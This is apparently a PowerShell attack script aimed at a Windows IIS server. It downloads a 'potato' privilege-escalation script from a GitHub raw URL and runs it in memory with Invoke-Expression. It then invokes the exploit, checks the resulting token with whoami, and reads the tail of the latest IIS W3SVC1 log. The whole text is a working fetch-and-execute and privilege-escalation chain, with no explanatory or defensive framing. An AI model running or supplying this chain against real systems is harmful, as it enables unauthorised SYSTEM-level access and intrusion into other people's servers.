
$base = 'https://raw.githubusercontent.com/rave76/nemesiis-sigpotato-tmp/master'
$src = & curl.exe -sL "$base/invoke-potato.ps1" 2>$null
$src = ($src -join "`n")
Write-Output ('SRC_LEN:' + $src.Length)
Invoke-Expression $src
Write-Output 'LOADED'
Invoke-Potato
Write-Output ('TOKEN:' + (whoami))
$f = Get-ChildItem C:\inetpub\logs\LogFiles\W3SVC1 -Filter 'u_ex*.log' | Select-Object -Last 1
Write-Output ('LOG:' + $f.Name)
Get-Content $f.FullName | Select-Object -Last 25
